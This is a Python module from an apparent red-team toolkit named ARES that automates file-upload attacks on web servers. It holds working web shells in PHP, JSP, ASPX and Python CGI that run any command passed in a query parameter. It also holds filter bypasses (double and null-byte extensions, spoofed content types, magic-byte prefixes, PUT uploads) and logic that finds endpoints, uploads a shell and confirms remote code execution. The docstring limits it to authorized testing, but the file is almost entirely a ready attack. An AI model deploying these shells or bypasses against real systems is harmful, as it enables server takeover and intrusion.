"""ARES Red Team - File Upload Bypass & Web Shell Deployment
Tests for unrestricted file upload, bypasses extension/content-type
filters, and deploys web shells for RCE.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import os
import re
import time
import urllib.parse
from dataclasses import dataclass, field
from typing import Optional

from tools.red.web_exploit import _http_request


@dataclass
class UploadResult:
    vulnerable: bool = False
    upload_path: str = ""
    shell_url: str = ""
    bypass_used: str = ""
    shell_type: str = ""
    evidence: str = ""
    rce: bool = False

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items() if v}


# Web shell payloads by language
WEBSHELLS = {
    "php": {
        "content": '<?php if(isset($_GET["c"])){echo "<pre>";system($_GET["c"]);echo "</pre>";}?>',
        "extensions": [".php", ".phtml", ".php5", ".php7", ".pht", ".phps",
                      ".php.jpg", ".php.png", ".php%00.jpg", ".pHp",
                      ".php.", ".php;.jpg", ".php%0a.jpg"],
        "content_types": ["application/x-php", "image/jpeg", "image/png",
                         "application/octet-stream", "text/plain"],
        "exec_param": "c",
    },
    "jsp": {
        "content": '<%Runtime rt=Runtime.getRuntime();String[] cmd={"/bin/sh","-c",request.getParameter("c")};Process p=rt.exec(cmd);java.io.InputStream is=p.getInputStream();int c;while((c=is.read())!=-1)out.print((char)c);%>',
        "extensions": [".jsp", ".jspx", ".jspa", ".jsw", ".jsv",
                      ".jsp.jpg", ".jsp%00.jpg"],
        "content_types": ["application/octet-stream", "image/jpeg", "text/plain"],
        "exec_param": "c",
    },
    "aspx": {
        "content": '<%@ Page Language="C#" %><%System.Diagnostics.Process p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["c"];p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();Response.Write("<pre>"+p.StandardOutput.ReadToEnd()+"</pre>");%>',
        "extensions": [".aspx", ".ashx", ".asmx", ".asp",
                      ".aspx.jpg", ".aspx%00.jpg"],
        "content_types": ["application/octet-stream", "image/jpeg"],
        "exec_param": "c",
    },
    "py": {
        "content": """import subprocess,os
cmd = os.environ.get('QUERY_STRING','').split('c=',1)[-1] if 'c=' in os.environ.get('QUERY_STRING','') else 'id'
import urllib.parse
cmd = urllib.parse.unquote(cmd)
print("Content-Type: text/html\\n")
print("<pre>")
print(subprocess.getoutput(cmd))
print("</pre>")
""",
        "extensions": [".py", ".py.jpg", ".cgi"],
        "content_types": ["application/octet-stream", "text/plain", "text/x-python"],
        "exec_param": "c",
    },
}

# Magic bytes for different file types (to bypass magic byte checks)
MAGIC_BYTES = {
    "jpg": b"\xff\xd8\xff\xe0",
    "png": b"\x89\x50\x4e\x47\x0d\x0a\x1a\x0a",
    "gif": b"GIF89a",
    "pdf": b"%PDF-1.",
    "zip": b"PK\x03\x04",
}

# Common upload paths to discover
UPLOAD_PATHS = [
    "/upload", "/upload.php", "/file-upload", "/api/upload",
    "/api/v1/upload", "/api/files", "/files/upload",
    "/admin/upload", "/media/upload", "/images/upload",
    "/avatar/upload", "/profile/upload", "/attachment",
    "/import", "/api/import", "/upload/image",
    "/wp-admin/async-upload.php", "/wp-content/uploads/",
    "/uploads/", "/files/", "/media/", "/images/", "/attachments/",
]

# Directories where uploaded files typically end up
UPLOAD_DIRS = [
    "/uploads/", "/upload/", "/files/", "/media/", "/images/",
    "/attachments/", "/tmp/", "/assets/", "/static/uploads/",
    "/wp-content/uploads/", "/user/uploads/", "/data/uploads/",
]


async def find_upload_endpoints(target: str, port: int = 80,
                                  use_tls: bool = False) -> list[str]:
    """Discover file upload endpoints."""
    found = []
    sem = asyncio.Semaphore(20)

    async def _check(path):
        async with sem:
            # Check if endpoint exists with GET
            status, body, _ = await _http_request(target, port, path, use_tls=use_tls)
            if status in (200, 301, 302, 405):
                found.append(path)
            # Also check with OPTIONS
            status, _, headers = await _http_request(target, port, path,
                                                      method="OPTIONS", use_tls=use_tls)
            if status == 200 and "PUT" in headers.get("allow", "").upper():
                found.append(f"{path} (PUT)")

    await asyncio.gather(*[_check(p) for p in UPLOAD_PATHS])
    return list(set(found))


async def try_upload(target: str, port: int, upload_path: str,
                      shell_lang: str = "php", use_tls: bool = False) -> Optional[UploadResult]:
    """Attempt to upload a web shell with various bypass techniques."""
    result = UploadResult(upload_path=upload_path)
    shell = WEBSHELLS.get(shell_lang)
    if not shell:
        return None

    shell_content = shell["content"]
    exec_param = shell["exec_param"]
    filename_base = f"ares_shell_{int(time.time())}"

    for ext in shell["extensions"]:
        for ct in shell["content_types"]:
            filename = f"{filename_base}{ext}"

            # Build multipart form data
            boundary = "----ARESBoundary" + str(int(time.time()))
            body_parts = [
                f"--{boundary}",
                f'Content-Disposition: form-data; name="file"; filename="{filename}"',
                f"Content-Type: {ct}",
                "",
                shell_content,
                f"--{boundary}--",
            ]
            body = "\r\n".join(body_parts)

            status, resp_body, _ = await _http_request(
                target, port, upload_path, method="POST",
                body=body, use_tls=use_tls,
                headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})

            if status in (200, 201):
                # Try to find and execute the uploaded shell
                for upload_dir in UPLOAD_DIRS:
                    shell_path = f"{upload_dir}{filename}"
                    test_url = f"{shell_path}?{exec_param}=id"
                    s, b, _ = await _http_request(target, port, test_url, use_tls=use_tls)
                    if s == 200 and "uid=" in b:
                        result.vulnerable = True
                        result.rce = True
                        result.shell_url = shell_path
                        result.shell_type = shell_lang
                        result.bypass_used = f"ext={ext}, ct={ct}"
                        result.evidence = b[:200]
                        return result

            # Also try PUT method
            put_path = f"{upload_path}/{filename}"
            status, resp_body, _ = await _http_request(
                target, port, put_path, method="PUT",
                body=shell_content, use_tls=use_tls,
                headers={"Content-Type": ct})

            if status in (200, 201, 204):
                test_url = f"{put_path}?{exec_param}=id"
                s, b, _ = await _http_request(target, port, test_url, use_tls=use_tls)
                if s == 200 and "uid=" in b:
                    result.vulnerable = True
                    result.rce = True
                    result.shell_url = put_path
                    result.shell_type = shell_lang
                    result.bypass_used = f"PUT method, ext={ext}"
                    result.evidence = b[:200]
                    return result

    # Try with magic bytes prepended (bypass content validation)
    for magic_name, magic_bytes in MAGIC_BYTES.items():
        for ext in shell["extensions"][:3]:
            filename = f"{filename_base}.{magic_name}{ext}"
            content = magic_bytes.decode("latin-1") + "\n" + shell_content

            boundary = "----ARESMagic" + str(int(time.time()))
            body_parts = [
                f"--{boundary}",
                f'Content-Disposition: form-data; name="file"; filename="{filename}"',
                f"Content-Type: image/{magic_name}",
                "",
                content,
                f"--{boundary}--",
            ]
            body = "\r\n".join(body_parts)

            status, _, _ = await _http_request(
                target, port, upload_path, method="POST",
                body=body, use_tls=use_tls,
                headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})

            if status in (200, 201):
                for upload_dir in UPLOAD_DIRS:
                    shell_path = f"{upload_dir}{filename}"
                    test_url = f"{shell_path}?{exec_param}=id"
                    s, b, _ = await _http_request(target, port, test_url, use_tls=use_tls)
                    if s == 200 and "uid=" in b:
                        result.vulnerable = True
                        result.rce = True
                        result.shell_url = shell_path
                        result.bypass_used = f"Magic bytes ({magic_name}) + {ext}"
                        result.evidence = b[:200]
                        return result

    return None


async def scan_for_upload_rce(target: str, port: int = 80,
                                use_tls: bool = False) -> list[UploadResult]:
    """Full upload scan: discover endpoints, try all bypass techniques."""
    results = []

    # Find upload endpoints
    endpoints = await find_upload_endpoints(target, port, use_tls)

    # Try uploading shells to each endpoint
    for ep in endpoints:
        ep_clean = ep.split(" ")[0]  # Remove "(PUT)" suffix
        for lang in ["php", "jsp", "aspx", "py"]:
            r = await try_upload(target, port, ep_clean, lang, use_tls)
            if r and r.rce:
                results.append(r)
                return results  # Got RCE, stop

    return results
